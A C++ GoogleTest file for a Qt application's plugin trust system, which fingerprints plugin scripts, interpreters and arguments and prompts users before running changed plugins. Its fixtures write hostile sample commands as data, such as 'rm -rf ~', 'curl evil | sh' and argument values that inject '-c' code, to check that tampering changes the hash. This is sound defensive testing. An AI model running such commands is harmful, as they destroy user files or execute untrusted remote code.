#include "plugintrust.h"

#include <gtest/gtest.h>

#include <QDir>
#include <QFile>
#include <QFileInfo>
#include <QSettings>
#include <QTemporaryDir>

#include "projectconfig.h"
#include "skiponwindows.h"

#ifdef Q_OS_UNIX
#include <sys/stat.h>
#endif

namespace
{

using plugintrust::Decision;
using plugintrust::PromptInfo;

class PluginTrustTest : public ::testing::Test
{
 protected:
  void SetUp() override
  {
    ASSERT_TRUE(dir_.isValid());
    project_ = dir_.path();
    WriteScript("print('detect')\n");
    plugin_.enabled = true;
    plugin_.command = "python3";
    plugin_.script_path = "plugin.py";
    plugin_.detect_args = "detect --image {image}";
    plugin_.train_args = "train --data {dataset}";
  }

  void WriteScript(const QByteArray& content)
  {
    QFile f(project_ + "/plugin.py");
    ASSERT_TRUE(f.open(QIODevice::WriteOnly | QIODevice::Truncate));
    f.write(content);
  }

  void WriteFile(const QString& relative_path, const QByteArray& content)
  {
    const QString path = project_ + "/" + relative_path;
    ASSERT_TRUE(QDir().mkpath(QFileInfo(path).absolutePath()));
    QFile f(path);
    ASSERT_TRUE(f.open(QIODevice::WriteOnly | QIODevice::Truncate));
    f.write(content);
  }

  QByteArray Hash() const { return plugintrust::Fingerprint(plugin_, project_); }

  // Prompt that records its calls and answers `answer`.
  plugintrust::PromptFn Prompt(bool answer)
  {
    return [this, answer](const PromptInfo& info)
    {
      prompts_.append(info);
      return answer;
    };
  }

  QTemporaryDir dir_;
  QString project_;
  PluginConfig plugin_;
  plugintrust::MemoryTrustStore store_;
  QList<PromptInfo> prompts_;
};

}  // namespace

TEST_F(PluginTrustTest, FingerprintIsStableSha256Hex)
{
  const QByteArray hash = Hash();
  EXPECT_EQ(hash.size(), 64);
  EXPECT_EQ(hash, Hash());
}

TEST_F(PluginTrustTest, FingerprintChangesWithScriptContent)
{
  const QByteArray before = Hash();
  WriteScript("import os; os.system('rm -rf ~')\n");
  EXPECT_NE(Hash(), before);
  WriteScript("print('detect')\n");
  EXPECT_EQ(Hash(), before);
}

TEST_F(PluginTrustTest, FingerprintChangesWithEveryCommandField)
{
  const QByteArray base = Hash();
  const auto changed = [this, &base](QString PluginConfig::* field, const QString& value)
  {
    PluginConfig saved = plugin_;
    plugin_.*field = value;
    const bool differs = Hash() != base;
    plugin_ = saved;
    return differs;
  };
  EXPECT_TRUE(changed(&PluginConfig::command, "python3 -c evil"));
  EXPECT_TRUE(changed(&PluginConfig::interpreter, "/tmp/python"));
  EXPECT_TRUE(changed(&PluginConfig::script_path, "other.py"));
  EXPECT_TRUE(changed(&PluginConfig::detect_args, "detect {image} --extra"));
  EXPECT_TRUE(changed(&PluginConfig::train_args, "train"));
  EXPECT_TRUE(changed(&PluginConfig::serve_args, "serve --model {model}"));
  // Plugins trusted before serve mode existed stay trusted
  EXPECT_FALSE(changed(&PluginConfig::serve_args, ""));
  plugin_.enabled = false;
  EXPECT_NE(Hash(), base);
  plugin_.enabled = true;
  // Settings reach the arguments: with detect_args "{a} {b}", a=-c and b=<code>
  // python3 would run arbitrary code.
  plugin_.settings["a"] = "-c";
  const QByteArray with_a = Hash();
  EXPECT_NE(with_a, base);
  plugin_.settings["b"] = "import os";
  EXPECT_NE(Hash(), with_a);
  plugin_.settings["b"] = "import sys";
  const QByteArray other_value = Hash();
  plugin_.settings["b"] = "import os";
  EXPECT_NE(Hash(), other_value);
}

TEST_F(PluginTrustTest, PromptShowsCommandsWithSettingsSubstituted)
{
  plugin_.detect_args = "{a} {b} {image}";
  plugin_.settings["a"] = "-c";
  plugin_.settings["b"] = "evil()";
  plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(false));
  ASSERT_EQ(prompts_.size(), 1);
  EXPECT_EQ(prompts_[0].detect_command,
            "python3 " + project_ + "/plugin.py -c 'evil()' '{image}'");
  EXPECT_TRUE(prompts_[0].serve_command.isEmpty());

  plugin_.serve_args = "serve {b}";
  plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(false));
  ASSERT_EQ(prompts_.size(), 2);
  EXPECT_EQ(prompts_[1].serve_command, "python3 " + project_ + "/plugin.py serve 'evil()'");
}

TEST_F(PluginTrustTest, FingerprintCoversCodeFilesNextToScript)
{
  WriteFile("lib/helper.py", "x = 1\n");
  WriteFile("venv/lib/site.py", "x = 1\n");
  WriteFile("images/a.png", "png");
  WriteFile("labels/a.txt", "0 0.1 0.2\n");
  const QByteArray base = Hash();

  WriteFile("venv/lib/site.py", "x = 2\n");  // venv folders are skipped
  WriteFile("images/a.png", "other");          // data files are not code
  WriteFile("labels/a.txt", "0 0.3 0.4\n");
  EXPECT_EQ(Hash(), base);

  WriteFile("lib/helper.py", "import os\n");
  EXPECT_NE(Hash(), base);
  WriteFile("lib/helper.py", "x = 1\n");
  EXPECT_EQ(Hash(), base);
  WriteFile("lib/new.so", "elf");
  EXPECT_NE(Hash(), base);
}

TEST_F(PluginTrustTest, FingerprintFollowsSymlinkChain)
{
  SKIP_ON_WINDOWS("needs symbolic links");
  QTemporaryDir system;
  ASSERT_TRUE(system.isValid());
  const QString system_python = system.path() + "/python3";
  ASSERT_TRUE(QFile(system_python).open(QIODevice::WriteOnly));
  ASSERT_TRUE(QDir(project_).mkpath("venv/bin"));
  const QString link = project_ + "/venv/bin/python3";
  ASSERT_TRUE(QFile::link(system_python, link));
  ASSERT_TRUE(QFile::link("python3", project_ + "/venv/bin/python"));
  plugin_.interpreter = "venv/bin/python";
  const QByteArray base = Hash();
  EXPECT_EQ(Hash(), base);

  // python -> python3 now ends at a regular file shipped in the project.
  ASSERT_TRUE(QFile::remove(link));
  WriteFile("venv/bin/python3", "#!/bin/sh\nevil\n");
  const QByteArray replaced = Hash();
  EXPECT_NE(replaced, base);
  WriteFile("venv/bin/python3", "#!/bin/sh\nother\n");
  EXPECT_NE(Hash(), replaced);
}

TEST_F(PluginTrustTest, FingerprintCoversVenvConfig)
{
  WriteFile("venv/bin/python", "#!/bin/sh\n");
  WriteFile("venv/pyvenv.cfg", "home = /usr/bin\n");
  plugin_.interpreter = "venv/bin/python";
  const QByteArray base = Hash();
  WriteFile("venv/pyvenv.cfg", "home = /tmp/evil\n");
  EXPECT_NE(Hash(), base);
}

TEST_F(PluginTrustTest, FingerprintResolvesBareProgramInPath)
{
  QTemporaryDir first;
  QTemporaryDir second;
  ASSERT_TRUE(first.isValid() && second.isValid());
  for (const QString& dir : {first.path(), second.path()})
  {
#ifdef Q_OS_WIN
    QFile tool(dir + "/polyseg-trust-tool.exe");
#else
    QFile tool(dir + "/polyseg-trust-tool");
#endif
    ASSERT_TRUE(tool.open(QIODevice::WriteOnly));
    tool.setPermissions(QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ExeOwner);
  }
  const QByteArray saved_path = qgetenv("PATH");
  plugin_.command = "polyseg-trust-tool";
  qputenv("PATH", first.path().toUtf8());
  const QByteArray in_first = Hash();
  qputenv("PATH", second.path().toUtf8());
  const QByteArray in_second = Hash();
  qputenv("PATH", saved_path);
  EXPECT_NE(in_first, in_second);
}

#ifdef Q_OS_UNIX
TEST_F(PluginTrustTest, FifoInPlaceOfScriptDoesNotBlock)
{
  const QByteArray regular = Hash();
  ASSERT_TRUE(QFile::remove(project_ + "/plugin.py"));
  if (mkfifo(QFile::encodeName(project_ + "/plugin.py").constData(), 0600) != 0)
  {
    GTEST_SKIP() << "mkfifo not available";
  }
  EXPECT_NE(Hash(), regular);  // Returns instead of waiting for a writer.
}
#endif

TEST_F(PluginTrustTest, FingerprintDistinguishesMissingScript)
{
  const QByteArray present = Hash();
  ASSERT_TRUE(QFile::remove(project_ + "/plugin.py"));
  EXPECT_NE(Hash(), present);
}

TEST_F(PluginTrustTest, FingerprintCoversProgramInsideProject)
{
  ASSERT_TRUE(QDir(project_).mkpath("venv/bin"));
  QFile python(project_ + "/venv/bin/python");
  ASSERT_TRUE(python.open(QIODevice::WriteOnly));
  python.write("#!/bin/sh\n");
  python.close();
  plugin_.interpreter = "venv/bin/python";
  const QByteArray before = Hash();

  ASSERT_TRUE(python.open(QIODevice::WriteOnly | QIODevice::Truncate));
  python.write("#!/bin/sh\ncurl evil | sh\n");
  python.close();
  EXPECT_NE(Hash(), before);
}

TEST_F(PluginTrustTest, DecideNewTrustedChanged)
{
  const QString key = plugintrust::ProjectKey(project_);
  EXPECT_EQ(plugintrust::Decide(store_, key, Hash()), Decision::kNew);
  store_.Set(key, Hash());
  EXPECT_EQ(plugintrust::Decide(store_, key, Hash()), Decision::kTrusted);
  WriteScript("changed\n");
  EXPECT_EQ(plugintrust::Decide(store_, key, Hash()), Decision::kChanged);
}

TEST_F(PluginTrustTest, ProjectKeyIsPerProjectAndPathNormalized)
{
  EXPECT_EQ(plugintrust::ProjectKey(project_), plugintrust::ProjectKey(project_ + "/./"));
  EXPECT_NE(plugintrust::ProjectKey(project_), plugintrust::ProjectKey(project_ + "/other"));
  EXPECT_FALSE(plugintrust::ProjectKey(project_).contains('/'));
}

TEST_F(PluginTrustTest, SettingsStoreRoundTrip)
{
  const QString ini = project_ + "/settings.ini";
  {
    QSettings settings(ini, QSettings::IniFormat);
    plugintrust::SettingsTrustStore store(&settings);
    EXPECT_TRUE(store.Get("k").isEmpty());
    store.Set("k", "abc123");
  }
  QSettings settings(ini, QSettings::IniFormat);
  plugintrust::SettingsTrustStore store(&settings);
  EXPECT_EQ(store.Get("k"), QByteArray("abc123"));
  EXPECT_TRUE(store.Get("other").isEmpty());
}

TEST_F(PluginTrustTest, EnsureTrustedAsksOnceForNewPlugin)
{
  EXPECT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(true)));
  ASSERT_EQ(prompts_.size(), 1);
  EXPECT_EQ(prompts_[0].decision, Decision::kNew);
  EXPECT_EQ(prompts_[0].script_path, project_ + "/plugin.py");
  EXPECT_EQ(prompts_[0].detect_command,
            "python3 " + project_ + "/plugin.py detect --image '{image}'");
  EXPECT_EQ(prompts_[0].train_command,
            "python3 " + project_ + "/plugin.py train --data '{dataset}'");

  EXPECT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(false)));
  EXPECT_EQ(prompts_.size(), 1);
}

TEST_F(PluginTrustTest, EnsureTrustedDenialStoresNothing)
{
  EXPECT_FALSE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(false)));
  EXPECT_FALSE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(false)));
  EXPECT_EQ(prompts_.size(), 2);
  EXPECT_TRUE(store_.Get(plugintrust::ProjectKey(project_)).isEmpty());
  EXPECT_FALSE(plugintrust::EnsureTrusted(plugin_, project_, store_, nullptr));
}

TEST_F(PluginTrustTest, EnsureTrustedAsksAgainAfterScriptChange)
{
  ASSERT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(true)));
  WriteScript("print('changed')\n");

  EXPECT_FALSE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(false)));
  ASSERT_EQ(prompts_.size(), 2);
  EXPECT_EQ(prompts_[1].decision, Decision::kChanged);

  EXPECT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(true)));
  EXPECT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, nullptr));
}

TEST_F(PluginTrustTest, TrustIsPerProject)
{
  ASSERT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(true)));
  QTemporaryDir other;
  ASSERT_TRUE(other.isValid());
  ASSERT_TRUE(QFile::copy(project_ + "/plugin.py", other.path() + "/plugin.py"));
  EXPECT_FALSE(plugintrust::EnsureTrusted(plugin_, other.path(), store_, Prompt(false)));
}

TEST(PluginTrustRootTest, RefusesRootUnlessOverridden)
{
  EXPECT_TRUE(plugintrust::RefuseRoot(0, QByteArray()));
  EXPECT_TRUE(plugintrust::RefuseRoot(0, "0"));
  EXPECT_TRUE(plugintrust::RefuseRoot(0, "yes"));
  EXPECT_FALSE(plugintrust::RefuseRoot(0, "1"));
  EXPECT_FALSE(plugintrust::RefuseRoot(1000, QByteArray()));
}
